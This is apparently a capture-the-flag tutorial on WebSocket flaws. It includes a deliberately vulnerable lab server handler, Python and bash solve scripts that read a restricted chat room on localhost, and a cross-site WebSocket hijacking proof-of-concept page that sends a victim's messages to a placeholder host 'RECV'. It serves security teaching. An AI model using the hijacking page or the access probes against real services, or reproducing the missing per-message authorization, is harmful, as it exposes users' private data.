# WebSocket Vulnerabilities

> **Category:** Web · Advanced · **Difficulty:** Intermediate · **Lab demo:** `solves/s36_websocket.py` (verified ✔, `websockets` server)
> **Related:** [25 Access control](../../challenge-types/broken-access-control/README.md) · [14 CSRF](../../challenge-types/cross-site-request-forgery/README.md) · [08 SQLi](../../challenge-types/sql-injection/README.md)
> **Practice first:** exercise W36 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** WebSockets keep a two-way connection open after an HTTP "upgrade" handshake. Security checks that exist on HTTP endpoints are often **missing on WebSocket message handlers**, which accept message types the UI never sends. The handshake itself can also be hijacked cross-site (CSWSH).
- **Objective:** Send unauthorised actions or read restricted channels; inject into message fields; hijack a victim's socket.
- **Concepts:** Upgrade handshake, message protocols (usually JSON), per-message authorization, Origin checks.
- **Why organisers use it:** Proxies and scanners handle WebSockets poorly, so players must read the protocol manually.
- **Difficulty:** Intermediate.

## Recognition
- **Signals:** `ws://` or `wss://` URLs in JS (`new WebSocket(...)`, socket.io `io(...)`); HTTP 101 Switching Protocols in the network tab; live chat, notifications, multiplayer games, dashboards.
- **Descriptions:** "Real-time chat", "Live admin channel", "Only admins can join #admins".
- **Where to look in the JS:** the list of `action`/`type` values the client sends, and the handlers for messages received.

## Prerequisites
- **Essential:** After the handshake, **each message** must be authorized by the server. Checking only at connection time (or only in the UI) is a bug. The client can send any message type and any field.
- **Helpful:**
  - **CSWSH (cross-site WebSocket hijacking):** the handshake carries cookies. If the server doesn't check `Origin`, your page can open a socket *as the victim* and read its messages (WebSockets aren't covered by CORS).
  - socket.io uses its own framing (`42["event",{…}]`) over WebSocket or long-polling.
- **Advanced:** Injection in message fields (SQLi/XSS in chat messages rendered to others), race conditions on message handling, smuggling via Upgrade headers.

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp → Proxy → WebSockets history; Repeater | Intercept and replay WS messages | Repeater supports WS |
| `websocat` | CLI client | `websocat ws://t/chat` and type JSON |
| Python `websockets` | Scripted client | see solve |
| DevTools → Network → WS → Messages | See the protocol | fastest way to learn message formats |

### Scripts and automation
- **Reusable WS client:**
  ```python
  import asyncio, json, websockets
  async def ws_send(url, *msgs):
      async with websockets.connect(url) as ws:
          print("<", await ws.recv())
          for m in msgs:
              await ws.send(json.dumps(m)); print(">", m, "\n<", await ws.recv())
  asyncio.run(ws_send("ws://t/chat", {"action": "help"}, {"action": "history", "room": "admins"}))
  ```
- **CSWSH PoC page:**
  ```html
  <script>
  const ws = new WebSocket("wss://target/chat");          // victim's cookies are attached
  ws.onopen = () => ws.send(JSON.stringify({action:"history", room:"admins"}));
  ws.onmessage = e => fetch("https://RECV/c", {method:"POST", body:e.data});
  </script>
  ```

## Solving workflow
1. **Find the socket URL and protocol:** DevTools WS frames, JS source (`send(JSON.stringify({action:…}))`).
2. **Connect with your own client** and replay a normal message.
3. **Enumerate actions:** send an unknown action; servers often reply with the valid ones. Also grep the JS for every action string.
4. **Escalate one field at a time:** other rooms/channels (`admins`), other user IDs, admin actions (`kick`, `history`, `export`), extra fields (`role`).
5. **Test message-field injection** if messages are stored or rendered (XSS/SQLi probes).
6. **Test CSWSH:** does the handshake accept a foreign `Origin`? If so, write a PoC page that opens the socket with the victim's cookies and exfiltrates messages.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Join our live chat! Guests can only see #general. #admins is for staff."* Target: `ws://127.0.0.1:5006/chat`.

**Vulnerable code:**
<!-- BEGIN lab-source services/ws_server.py:handler -->
_Vulnerable code: `challenges/web/scripts/lab/services/ws_server.py`_

```python
async def handler(ws):
    await ws.send(json.dumps({"hello": "guest", "rooms_you_can_join": ["general"]}))
    async for msg in ws:
        try:
            m = json.loads(msg)
        except json.JSONDecodeError:
            await ws.send(json.dumps({"error": "send JSON"}))
            continue
        if m.get("action") == "history":
            room = m.get("room", "general")
            await ws.send(json.dumps({"room": room, "messages": ROOMS.get(room, [])}))
        elif m.get("action") == "say":
            ROOMS["general"].append(str(m.get("text", ""))[:200])
            await ws.send(json.dumps({"ok": True}))
        else:
            await ws.send(json.dumps({"error": "unknown action", "actions": ["history", "say"]}))
```
<!-- END lab-source services/ws_server.py:handler -->

**Solve script:**
<!-- BEGIN demo-code s36 -->
_File: `challenges/web/scripts/lab/solves/s36_websocket.py`_

```python
"""36 WebSocket: the HTTP side checks roles; the message handler does not."""
import asyncio
import json
import websockets
from common import step, show, find_flag, done


async def main():
    async with websockets.connect("ws://127.0.0.1:5006/chat") as ws:
        show("hello", await ws.recv())
        step("Unknown action -> the server lists what it supports")
        await ws.send(json.dumps({"action": "help"}))
        show("help", await ws.recv())
        step("Read our allowed room")
        await ws.send(json.dumps({"action": "history", "room": "general"}))
        show("general", await ws.recv())
        step("Ask for a room we were never offered")
        await ws.send(json.dumps({"action": "history", "room": "admins"}))
        msg = await ws.recv()
        show("admins", msg)
        return find_flag(msg)

done(asyncio.run(main()))
```
<!-- END demo-code s36 -->

**Actual output:**
<!-- BEGIN demo-output s36 -->
```text
$ python3 solves/s36_websocket.py
hello: {"hello": "guest", "rooms_you_can_join": ["general"]}
[*] Unknown action -> the server lists what it supports
    help: {"error": "unknown action", "actions": ["history", "say"]}
[*] Read our allowed room
    general: {"room": "general", "messages": ["welcome!"]}
[*] Ask for a room we were never offered
    admins: {"room": "admins", "messages": ["deploy key: FLAG{websocket_messages_need_authz_too}"]}
[+] FLAG: FLAG{websocket_messages_need_authz_too}
```
<!-- END demo-output s36 -->

**Interpretation:** The greeting says guests can join `general`. Sending an unknown action makes the server list its actions (`history`, `say`). `history` for `general` works as expected; `history` for `admins`, a room we were never offered, also works and leaks the deploy key.

**Why it works:** "Rooms you can join" was a UI hint, not a server-side rule. The `history` handler never checks the requester's role against the room. Fix: authorize every message against the authenticated identity bound to the connection.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s36 -->
_File: `challenges/web/scripts/lab/solves/s36_websocket.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 36 WebSocket from a Kali terminal: websocat is the usual client (`websocat ws://host/chat`); here the
# `websockets` package's CLI client (python3 -m websockets) does the same: one JSON message per line.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
W=ws://127.0.0.1:5006/chat
{ echo '{"action":"help"}'; echo '{"action":"history","room":"general"}'; echo '{"action":"history","room":"admins"}'; sleep 2; } \
  | timeout 6 python3 -m websockets $W 2>/dev/null | sed 's/^< //' | tee /tmp/wk/w36 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w36 | head -1)"
```
<!-- END demo-kali s36 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s36 -->
```text
$ bash solves/s36_websocket.sh
Connected to ws://127.0.0.1:5006/chat.
> > 7
[A[L< {"hello": "guest", "rooms_you_can_join": ["general"]}
8[B> > 7
[A[L< {"error": "unknown action", "actions": ["history", "say"]}
8[B7
[A[L< {"room": "general", "messages": ["welcome!"]}
8[B7
[A[L< {"room": "admins", "messages": ["deploy key: FLAG{websocket_messages_need_authz_too}"]}
8[B
[KConnection closed: 1000 (OK).
[+] FLAG: FLAG{websocket_messages_need_authz_too}
```
<!-- END demo-kali-output s36 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Only watching HTTP history in Burp:** WS messages are in the separate WebSockets tab.
- **socket.io framing:** raw JSON won't work. Use the `42["event",data]` format, or a socket.io client library.
- **Handshake auth:** some servers expect a token in the first message or URL (`?token=`). Copy it from the browser.
- **Dead end:** every handler checks roles and the handshake checks Origin. Look for injection in rendered messages.

### Advanced techniques and variations
- **Stored XSS via chat messages** rendered in an admin dashboard ([11](../../challenge-types/stored-xss/README.md)).
- **IDOR in message fields** (`{"action":"dm_history","user":1}`).
- **Rate-limit bypass:** WS messages often skip HTTP rate limiting, so brute force works over the socket.
- **Handshake header tricks:** `X-Forwarded-For` on the Upgrade request to impersonate internal clients.

## Quick reference
| | |
|---|---|
| **Recognise** | `ws://`/`wss://`, 101 Switching Protocols, live features |
| **First 3 actions** | read protocol in DevTools WS frames · send unknown action (enumerate) · request other rooms/IDs/admin actions |
| **Tools** | Burp WS history/Repeater, websocat, Python websockets |
| **Key payloads** | `{"action":"history","room":"admins"}` · CSWSH page with foreign Origin |
| **Next steps** | stored injection → [11](../../challenge-types/stored-xss/README.md) · CSWSH → exfil |
| **Pitfalls** | missing WS tab, socket.io framing, handshake tokens |
